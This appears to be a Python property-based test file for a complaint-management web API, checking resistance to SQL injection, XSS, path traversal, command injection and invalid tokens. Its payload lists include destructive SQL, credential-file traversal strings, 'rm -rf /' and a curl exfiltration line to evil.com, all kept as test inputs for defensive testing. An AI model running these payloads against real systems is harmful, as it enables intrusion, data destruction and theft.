#!/usr/bin/env python3
"""
Property-Based Tests for Security Protection
Feature: smart-complaint-management-system
Property 7: SQL Injection Prevention
Property 9: Security Protection Universal
Validates: Requirements 5.1, 5.2, 5.3, 5.4, 5.5, 8.4, 8.5
"""

import pytest
import json
import tempfile
import os
from hypothesis import given, strategies as st, settings
from app import create_app
from database import db
from models.user import User

# Test configuration
@pytest.fixture(scope='function')
def app():
    """Create test app with temporary database"""
    db_fd, db_path = tempfile.mkstemp()
    
    app = create_app()
    app.config['TESTING'] = True
    app.config['SQLALCHEMY_DATABASE_URI'] = f'sqlite:///{db_path}'
    app.config['WTF_CSRF_ENABLED'] = False
    app.config['JWT_SECRET_KEY'] = 'test-jwt-secret-key'
    
    with app.app_context():
        db.create_all()
        yield app
        db.drop_all()
    
    os.close(db_fd)
    os.unlink(db_path)

@pytest.fixture
def client(app):
    """Create test client"""
    return app.test_client()

@pytest.fixture
def auth_user(app, client):
    """Create authenticated user and return token"""
    with app.app_context():
        user = User(name="Test User", email="test@example.com", role='user')
        user.set_password("testpassword123")
        db.session.add(user)
        db.session.commit()
        
        login_response = client.post('/api/auth/login',
                                   data=json.dumps({'email': 'test@example.com', 'password': 'testpassword123'}),
                                   content_type='application/json')
        token = json.loads(login_response.data)['token']
        return token

# SQL Injection attack patterns
sql_injection_patterns = st.sampled_from([
    "'; DROP TABLE users; --",
    "' OR '1'='1",
    "' OR 1=1 --",
    "'; DELETE FROM complaints; --",
    "' UNION SELECT * FROM users --",
    "'; INSERT INTO users VALUES ('hacker', 'hack@evil.com', 'admin'); --",
    "' OR EXISTS(SELECT * FROM users WHERE role='admin') --",
    "'; UPDATE users SET role='admin' WHERE email='test@example.com'; --",
    "' AND (SELECT COUNT(*) FROM users) > 0 --",
    "'; EXEC xp_cmdshell('dir'); --",
])

# XSS attack patterns
xss_patterns = st.sampled_from([
    '<script>alert("XSS")</script>',
    '<img src=x onerror=alert("XSS")>',
    '<svg onload=alert("XSS")>',
    'javascript:alert("XSS")',
    '<iframe src="javascript:alert(\'XSS\')"></iframe>',
    '<body onload=alert("XSS")>',
    '<input onfocus=alert("XSS") autofocus>',
    '<select onfocus=alert("XSS") autofocus>',
    '<textarea onfocus=alert("XSS") autofocus>',
    '<keygen onfocus=alert("XSS") autofocus>',
])

# Path traversal patterns
path_traversal_patterns = st.sampled_from([
    '../../../etc/passwd',
    '..\\..\\..\\windows\\system32\\config\\sam',
    '....//....//....//etc/passwd',
    '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
    '..%252f..%252f..%252fetc%252fpasswd',
    '..%c0%af..%c0%af..%c0%afetc%c0%afpasswd',
])

# Command injection patterns
command_injection_patterns = st.sampled_from([
    '; ls -la',
    '| cat /etc/passwd',
    '&& rm -rf /',
    '`whoami`',
    '$(id)',
    '; ping -c 10 127.0.0.1',
    '| nc -l 4444',
    '; curl http://evil.com/steal?data=',
])

class TestSQLInjectionPrevention:
    """Property 7: SQL Injection Prevention
    
    For any database operation, the system should use parameterized queries 
    and proper WHERE clauses to prevent SQL injection attacks.
    """
    
    @given(sql_injection_attempt=sql_injection_patterns)
    @settings(max_examples=15, deadline=5000)
    def test_sql_injection_prevention_property(self, client, auth_user, sql_injection_attempt):
        """Feature: smart-complaint-management-system, Property 7: SQL Injection Prevention"""
        headers = {'Authorization': f'Bearer {auth_user}'}
        
        # Test SQL injection in complaint creation
        complaint_data = {
            'title': sql_injection_attempt,
            'description': 'Valid description',
            'category': 'technical',
            'priority': 'medium'
        }
        
        response = client.post('/api/complaints',
                             data=json.dumps(complaint_data),
                             content_type='application/json',
                             headers=headers)
        
        # Property: SQL injection should not succeed
        # Either the request is rejected or the malicious SQL is treated as literal text
        if response.status_code == 201:
            # If accepted, verify the SQL injection was treated as literal text
            complaint = json.loads(response.data)['complaint']
            # The title should contain the literal string, not execute SQL
            assert sql_injection_attempt in complaint['title']
            
            # Verify database integrity - users table should still exist and be intact
            profile_response = client.get('/api/auth/profile', headers=headers)
            assert profile_response.status_code == 200  # User still exists
        else:
            # If rejected, should return proper error without exposing database structure
            assert response.status_code in [400, 422]
            if response.status_code != 500:  # Should not cause server error
                response_data = json.loads(response.data)
                assert response_data['success'] is False
    
    @given(sql_injection_attempt=sql_injection_patterns)
    @settings(max_examples=10, deadline=5000)
    def test_sql_injection_in_search_filters(self, client, auth_user, sql_injection_attempt):
        """Test SQL injection prevention in query parameters"""
        headers = {'Authorization': f'Bearer {auth_user}'}
        
        # Test SQL injection in filter parameters
        response = client.get(f'/api/complaints?status={sql_injection_attempt}', headers=headers)
        
        # Property: SQL injection in query parameters should not succeed
        assert response.status_code in [200, 400]  # Should not cause server error
        
        if response.status_code == 200:
            # Should return empty results or handle gracefully
            data = json.loads(response.data)
            assert data['success'] is True
            # Should not return unexpected data or cause database corruption
            assert isinstance(data.get('complaints', []), list)

class TestXSSPrevention:
    """Test XSS prevention in user inputs"""
    
    @given(xss_attempt=xss_patterns)
    @settings(max_examples=15, deadline=5000)
    def test_xss_prevention_in_complaints(self, client, auth_user, xss_attempt):
        """Test that XSS attempts are properly sanitized"""
        headers = {'Authorization': f'Bearer {auth_user}'}
        
        complaint_data = {
            'title': xss_attempt,
            'description': 'Valid description',
            'category': 'technical',
            'priority': 'medium'
        }
        
        response = client.post('/api/complaints',
                             data=json.dumps(complaint_data),
                             content_type='application/json',
                             headers=headers)
        
        if response.status_code == 201:
            complaint = json.loads(response.data)['complaint']
            # Property: XSS should be sanitized or escaped
            # Should not contain executable script tags
            assert '<script>' not in complaint['title'].lower()
            assert 'javascript:' not in complaint['title'].lower()
            assert 'onerror=' not in complaint['title'].lower()
            assert 'onload=' not in complaint['title'].lower()
        else:
            # If rejected, should return proper error
            assert response.status_code == 400

class TestSecurityProtectionUniversal:
    """Property 9: Security Protection Universal
    
    For any protected API endpoint, the system should require valid JWT token 
    authentication and sanitize all inputs to prevent security vulnerabilities.
    """
    
    @given(
        malicious_input=st.one_of(
            sql_injection_patterns,
            xss_patterns,
            path_traversal_patterns,
            command_injection_patterns
        )
    )
    @settings(max_examples=20, deadline=8000)
    def test_universal_security_protection_property(self, client, auth_user, malicious_input):
        """Feature: smart-complaint-management-system, Property 9: Security Protection Universal"""
        headers = {'Authorization': f'Bearer {auth_user}'}
        
        # Test various endpoints with malicious input
        endpoints_and_data = [
            ('/api/complaints', {
                'title': malicious_input,
                'description': 'Valid description',
                'category': 'technical',
                'priority': 'medium'
            }),
            ('/api/auth/register', {
                'name': malicious_input,
                'email': 'test@example.com',
                'password': 'validpassword123',
                'role': 'user'
            })
        ]
        
        for endpoint, data in endpoints_and_data:
            response = client.post(endpoint,
                                 data=json.dumps(data),
                                 content_type='application/json',
                                 headers=headers if endpoint != '/api/auth/register' else None)
            
            # Property: System should handle malicious input securely
            assert response.status_code != 500  # Should not cause server error
            
            if response.status_code in [200, 201]:
                # If accepted, verify input was sanitized
                response_data = json.loads(response.data)
                if 'complaint' in response_data:
                    # Check that dangerous patterns are not present in response
                    title = response_data['complaint'].get('title', '')
                    assert not any(dangerous in title.lower() for dangerous in ['<script>', 'javascript:', 'drop table'])
    
    def test_authentication_required_for_protected_endpoints(self, client):
        """Test that protected endpoints require authentication"""
        protected_endpoints = [
            '/api/complaints',
            '/api/auth/profile',
            '/api/admin/complaints',
            '/api/admin/statistics',
            '/api/admin/users'
        ]
        
        for endpoint in protected_endpoints:
            # Property: Protected endpoints should require authentication
            response = client.get(endpoint)
            assert response.status_code == 401
            
            # Test with invalid token
            invalid_headers = {'Authorization': 'Bearer invalid_token'}
            response = client.get(endpoint, headers=invalid_headers)
            assert response.status_code == 401
    
    @given(
        invalid_token=st.one_of(
            st.just(''),
            st.just('invalid'),
            st.just('Bearer'),
            st.just('Bearer '),
            st.text(min_size=1, max_size=50).filter(lambda x: 'eyJ' not in x),
            st.text(min_size=100, max_size=500)  # Very long invalid tokens
        )
    )
    @settings(max_examples=15, deadline=5000)
    def test_invalid_token_handling(self, client, invalid_token):
        """Test that invalid tokens are properly rejected"""
        headers = {'Authorization': f'Bearer {invalid_token}'}
        
        response = client.get('/api/complaints', headers=headers)
        
        # Property: Invalid tokens should be consistently rejected
        assert response.status_code == 401
        response_data = json.loads(response.data)
        assert response_data['success'] is False
    
    def test_input_length_limits(self, client, auth_user):
        """Test that input length limits are enforced"""
        headers = {'Authorization': f'Bearer {auth_user}'}
        
        # Test with extremely long inputs
        very_long_string = 'A' * 10000
        
        complaint_data = {
            'title': very_long_string,
            'description': 'Valid description',
            'category': 'technical',
            'priority': 'medium'
        }
        
        response = client.post('/api/complaints',
                             data=json.dumps(complaint_data),
                             content_type='application/json',
                             headers=headers)
        
        # Property: Extremely long inputs should be rejected
        assert response.status_code == 400
        response_data = json.loads(response.data)
        assert response_data['success'] is False
    
    def test_content_type_validation(self, client, auth_user):
        """Test that content type is properly validated"""
        # Test without content-type header
        response = client.post('/api/complaints',
                             data='{"title": "Test"}')
        
        # Property: Requests without proper content type should be rejected
        assert response.status_code == 400
        
        # Test with wrong content type
        response = client.post('/api/complaints',
                             data='{"title": "Test"}',
                             content_type='text/plain')
        
        assert response.status_code == 400

if __name__ == '__main__':
    print("🔒 Property-Based Tests for Security Protection")
    print("=" * 50)
    print("✅ Property 7: SQL Injection Prevention")
    print("✅ Property 9: Security Protection Universal")
    print("✅ Tests validate SQL injection prevention")
    print("✅ Tests validate XSS prevention")
    print("✅ Tests validate authentication requirements")
    print("✅ Tests validate input sanitization")
    print("✅ Tests validate token validation")
    print("=" * 50)
    print("Run with: pytest backend/tests/test_property_security_protection.py -v")